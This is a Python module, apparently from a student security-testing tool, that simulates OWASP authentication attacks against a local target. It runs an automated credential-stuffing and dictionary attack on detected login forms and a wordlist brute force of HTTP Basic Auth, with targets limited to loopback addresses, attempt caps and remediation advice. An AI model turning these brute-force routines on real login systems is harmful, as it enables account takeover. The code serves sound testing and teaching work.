import base64
import ipaddress
import itertools
import threading
import time
from http.cookiejar import CookieJar
from html.parser import HTMLParser
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode, urljoin, urlsplit
from urllib.request import HTTPCookieProcessor, Request, build_opener
from typing import Callable, Optional


AUTHOR = "Membre 2"
OWASP_CATEGORY = "A07:2025 - Authentication Failures"
MAX_CREDENTIAL_PAIRS = 300
MAX_BASIC_ATTEMPTS = 500


class _FormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.hidden = {}
        self.password_names = []
        self.username_names = []
        self.form_action = None
        self.form_method = "GET"
        self._in_form = False

    def handle_starttag(self, tag, attrs):
        attributes = dict(attrs)
        if tag.lower() == "form":
            self._in_form = True
            self.form_action = attributes.get("action")
            self.form_method = (attributes.get("method") or "GET").upper()
            return
        if not self._in_form or tag.lower() != "input":
            return

        name = attributes.get("name")
        if not name:
            return
        input_type = (attributes.get("type") or "text").lower()
        if input_type == "hidden":
            self.hidden[name] = attributes.get("value", "")
        elif input_type == "password":
            self.password_names.append(name)
        else:
            lower_name = name.lower()
            if lower_name in ("username", "user", "login", "email", "userid", "name"):
                self.username_names.append(name)

    def handle_endtag(self, tag):
        if tag.lower() == "form":
            self._in_form = False


def _validate_target(target: str) -> str:
    parsed = urlsplit(target.strip())
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise ValueError("La cible doit être une URL HTTP(S) locale.")
    if parsed.username or parsed.password:
        raise ValueError("Les identifiants intégrés dans l'URL ne sont pas acceptés.")

    host = parsed.hostname.rstrip(".").lower()
    loopback = host == "localhost"
    if not loopback:
        try:
            loopback = ipaddress.ip_address(host).is_loopback
        except ValueError:
            loopback = False
    if not loopback:
        raise ValueError("Les attaques sont limitées à localhost et aux adresses loopback.")
    try:
        parsed.port
    except ValueError as exc:
        raise ValueError("Le port de la cible n'est pas valide.") from exc
    return target.strip().rstrip("/")


def _read_lines(filename: str) -> list[str]:
    path = Path(__file__).resolve().parent.parent / "wordlists" / filename
    if not path.is_file():
        return []
    values = []
    with path.open("r", encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            value = line.strip()
            if value and value not in values:
                values.append(value)
    return values


def _record(
    attack_name: str,
    target: str,
    status: str,
    severity: str,
    payload: str,
    proof: str,
    remediation: str,
) -> dict:
    return {
        "author": AUTHOR,
        "attack_name": attack_name,
        "owasp_category": OWASP_CATEGORY,
        "target": target,
        "status": status,
        "severity": severity,
        "payload": payload,
        "proof": proof,
        "remediation": remediation,
    }


def _find_password_form(discovery: Optional[dict]) -> Optional[dict]:
    for form in (discovery or {}).get("forms", []):
        inputs = form.get("inputs", []) if isinstance(form, dict) else []
        password_fields = [
            field for field in inputs
            if isinstance(field, dict) and str(field.get("type", "")).lower() == "password"
        ]
        if password_fields:
            return form
    return None


def _open_with_cookies():
    cookie_jar = CookieJar()
    return build_opener(HTTPCookieProcessor(cookie_jar)), cookie_jar


def _read_response(opener, url: str, method: str = "GET", data=None, headers=None):
    request_headers = {"User-Agent": "AttackSimulationTool/1.0"}
    if headers:
        request_headers.update(headers)
    request = Request(url, data=data, method=method, headers=request_headers)
    started = time.perf_counter()
    try:
        with opener.open(request, timeout=5) as response:
            body = response.read(262144).decode("utf-8", "replace")
            elapsed = time.perf_counter() - started
            return response.status, dict(response.headers.items()), body, elapsed
    except HTTPError as exc:
        try:
            body = exc.read(262144).decode("utf-8", "replace")
        finally:
            exc.close()
        elapsed = time.perf_counter() - started
        return exc.code, dict(exc.headers.items()), body, elapsed
    except URLError as exc:
        raise OSError(f"Connexion impossible à {url}: {exc.reason}") from exc


def _parse_form(html_body: str) -> _FormParser:
    parser = _FormParser()
    parser.feed(html_body)
    return parser


def _credential_attack(
    target: str,
    discovery: Optional[dict],
    stop_event: threading.Event,
    log: Callable[[str], None],
) -> dict:
    name = "Credential Stuffing & Dictionary Attack Automatisé sur Formulaires Détectés"
    remediation = (
        "Utiliser Argon2/bcrypt avec salage unique, verrouillage temporaire progressif, "
        "MFA, rate limiting et détection du credential stuffing."
    )
    form = _find_password_form(discovery)
    if form is None:
        return _record(
            name, target, "FAILED", "LOW",
            "Recherche de formulaires contenant un champ password",
            "Aucun formulaire de connexion détecté par le crawler.",
            remediation,
        )

    form_url = str(form.get("action") or urljoin(target + "/", "/login"))
    opener, _ = _open_with_cookies()
    started = time.perf_counter()
    try:
        get_code, _, get_body, baseline_time = _read_response(opener, form_url, "GET")
    except OSError as exc:
        return _record(name, form_url, "FAILED", "LOW", "GET du formulaire",
                       f"Impossible de charger le formulaire: {exc}", remediation)

    parser = _parse_form(get_body)
    password_name = parser.password_names[0] if parser.password_names else None
    if password_name is None:
        for field in form.get("inputs", []):
            if isinstance(field, dict) and str(field.get("type", "")).lower() == "password":
                password_name = str(field.get("name", ""))
                break
    if not password_name:
        return _record(name, form_url, "FAILED", "LOW", "Analyse du formulaire",
                       "Le formulaire contient un champ password non nommé.", remediation)

    username_name = parser.username_names[0] if parser.username_names else None
    if username_name is None:
        for field in form.get("inputs", []):
            if not isinstance(field, dict):
                continue
            candidate = str(field.get("name", "")).lower()
            if candidate in ("username", "user", "login", "email", "userid", "name"):
                username_name = str(field.get("name", ""))
                break
    username_name = username_name or "username"

    users = _read_lines("users.txt")
    passwords = _read_lines("passwords.txt")
    pairs = list(itertools.islice(itertools.product(users, passwords), MAX_CREDENTIAL_PAIRS))
    if not pairs:
        return _record(name, form_url, "FAILED", "LOW", "Chargement des dictionnaires",
                       "Les wordlists users.txt ou passwords.txt sont absentes ou vides.", remediation)

    baseline_samples = []
    observed_attempts = 0
    for username, password in pairs:
        if stop_event.is_set():
            break
        observed_attempts += 1
        payload = dict(parser.hidden)
        payload[username_name] = username
        payload[password_name] = password
        encoded = urlencode(payload).encode("utf-8")
        try:
            code, headers, body, elapsed = _read_response(
                opener,
                form_url,
                str(form.get("method", "POST")).upper(),
                encoded,
                {"Content-Type": "application/x-www-form-urlencoded"},
            )
        except OSError as exc:
            return _record(name, form_url, "FAILED", "LOW",
                           f"{username_name}:{password_name}",
                           f"Erreur réseau après {observed_attempts} tentative(s): {exc}", remediation)

        baseline_samples.append(elapsed)
        log(f"Credential test {observed_attempts}/{len(pairs)}: {username}:***")

        if code == 429:
            elapsed_total = time.perf_counter() - started
            return _record(
                name, form_url, "PROTECTED", "MEDIUM",
                f"{username_name}:{password_name}",
                f"Rate limiting/verrouillage détecté après {observed_attempts} tentatives "
                f"(HTTP 429), temps total {elapsed_total:.2f}s.",
                remediation,
            )
        if code == 401:
            continue
        if code in (200, 302):
            lower_body = body.lower()
            if "invalid" not in lower_body and "identifiants" not in lower_body:
                elapsed_total = time.perf_counter() - started
                return _record(
                    name, form_url, "VULNERABLE", "CRITICAL",
                    f"{username_name}={username};{password_name}={password}",
                    f"Paire compromise sur HTTP {code} après {observed_attempts} tentative(s), "
                    f"temps total {elapsed_total:.2f}s.",
                    remediation,
                )
        if len(baseline_samples) >= 4:
            recent = baseline_samples[-3:]
            if recent and sum(recent) / len(recent) > max(baseline_time * 3, 1.5):
                elapsed_total = time.perf_counter() - started
                return _record(
                    name, form_url, "PROTECTED", "MEDIUM",
                    f"{username_name}:{password_name}",
                    f"Ralentissement mesuré après {observed_attempts} tentatives "
                    f"({sum(recent) / len(recent):.2f}s moyen), temps total {elapsed_total:.2f}s.",
                    remediation,
                )

    elapsed_total = time.perf_counter() - started
    status = "FAILED" if stop_event.is_set() else "PROTECTED"
    proof = (
        f"Attaque arrêtée sur demande après {observed_attempts} tentatives."
        if stop_event.is_set()
        else f"{observed_attempts} tentatives terminées sans paire compromise ni HTTP 429 observé "
             f"(temps total {elapsed_total:.2f}s)."
    )
    return _record(name, form_url, status, "LOW",
                   f"{username_name}:{password_name}", proof, remediation)


def _basic_attack(
    target: str,
    stop_event: threading.Event,
    log: Callable[[str], None],
) -> dict:
    name = "Brute Force Combinatoire & HTTP Basic Auth"
    remediation = (
        "Désactiver les identifiants faibles, ajouter le rate limiting et verrouillage progressif, "
        "utiliser MFA et refuser les combinaisons courtes ou prévisibles."
    )
    endpoint = urljoin(target + "/", "/api/private")
    opener, _ = _open_with_cookies()
    try:
        code, headers, _, _ = _read_response(opener, endpoint, "GET")
    except OSError as exc:
        return _record(name, endpoint, "FAILED", "LOW",
                       "GET du endpoint pour détecter WWW-Authenticate",
                       f"Impossible de contacter l'endpoint: {exc}", remediation)

    challenge = next(
        (str(value) for name, value in headers.items()
         if name.lower() == "www-authenticate"),
        "",
    )
    if code != 401 or "basic" not in challenge.lower():
        return _record(
            name, endpoint, "FAILED", "LOW",
            "Détection HTTP 401 / WWW-Authenticate: Basic",
            f"Endpoint répond HTTP {code}; aucun challenge Basic détecté.",
            remediation,
        )

    users = _read_lines("users.txt")
    passwords = _read_lines("passwords.txt")
    candidates = []
    for username in users:
        for password in passwords:
            candidates.append((username, password))
            if len(candidates) >= MAX_BASIC_ATTEMPTS:
                break
        if len(candidates) >= MAX_BASIC_ATTEMPTS:
            break

    started = time.perf_counter()
    for index, (username, password) in enumerate(candidates, 1):
        if stop_event.is_set():
            break
        token = base64.b64encode(f"{username}:{password}".encode("utf-8")).decode("ascii")
        try:
            code, _, body, _ = _read_response(
                opener, endpoint, "GET", headers={"Authorization": f"Basic {token}"}
            )
        except OSError as exc:
            return _record(name, endpoint, "FAILED", "LOW", f"{username}:{password}",
                           f"Erreur réseau après {index} tentative(s): {exc}", remediation)

        log(f"Basic Auth test {index}/{len(candidates)}: {username}:***")
        if code == 429:
            elapsed = time.perf_counter() - started
            return _record(name, endpoint, "PROTECTED", "MEDIUM",
                           f"Authorization: Basic {username}:***",
                           f"Rate limiting/verrouillage HTTP 429 après {index} tentatives "
                           f"(temps {elapsed:.2f}s).",
                           remediation)
        if code == 200 or ("accès autorisé" in body.lower()):
            elapsed = time.perf_counter() - started
            return _record(
                name, endpoint, "VULNERABLE", "CRITICAL",
                f"{username}:{password}",
                f"Authentification Basic acceptée sur HTTP 200 après {index} tentative(s), "
                f"temps {elapsed:.2f}s.",
                remediation,
            )

    elapsed = time.perf_counter() - started
    status = "FAILED" if stop_event.is_set() else "PROTECTED"
    proof = (
        f"Attaque arrêtée sur demande après {index if candidates else 0} tentative(s)."
        if stop_event.is_set()
        else f"{len(candidates)} tentative(s) terminée(s) sans identifiant compromis "
             f"(temps {elapsed:.2f}s)."
    )
    return _record(name, endpoint, status, "LOW",
                   "Basic Authorization construit avec base64", proof, remediation)


def run(
    target: str,
    discovery: Optional[dict] = None,
    stop_event: Optional[threading.Event] = None,
    log_callback: Optional[Callable[[str], None]] = None,
    progress_callback: Optional[Callable[[float], None]] = None,
) -> list[dict]:
    target = _validate_target(target)
    stop_event = stop_event or threading.Event()
    log = log_callback or (lambda message: None)
    progress = progress_callback or (lambda value: None)

    if stop_event.is_set():
        return [
            _record("Credential Stuffing & Dictionary", target, "FAILED", "LOW",
                    "Campagne interrompue", "Test interrompu avant la première requête.",
                    "Utiliser Argon2/bcrypt, MFA et verrouillage progressif."),
            _record("Brute Force Combinatoire & HTTP Basic Auth", target, "FAILED", "LOW",
                    "Campagne interrompue", "Test interrompu avant la première requête.",
                    "Ajouter le rate limiting, le verrouillage et MFA."),
        ]

    log("Attaque 1 : credential stuffing sur les formulaires détectés.")
    first = _credential_attack(target, discovery, stop_event, log)
    progress(50)

    if stop_event.is_set():
        second = _record(
            "Brute Force Combinatoire & HTTP Basic Auth",
            target,
            "FAILED",
            "LOW",
            "Campagne interrompue",
            "Attaque interrompue avant l'essai HTTP Basic.",
            "Ajouter le rate limiting, le verrouillage progressif et MFA.",
        )
    else:
        log("Attaque 2 : brute force HTTP Basic Auth.")
        second = _basic_attack(target, stop_event, log)
    progress(100)
    return [first, second]
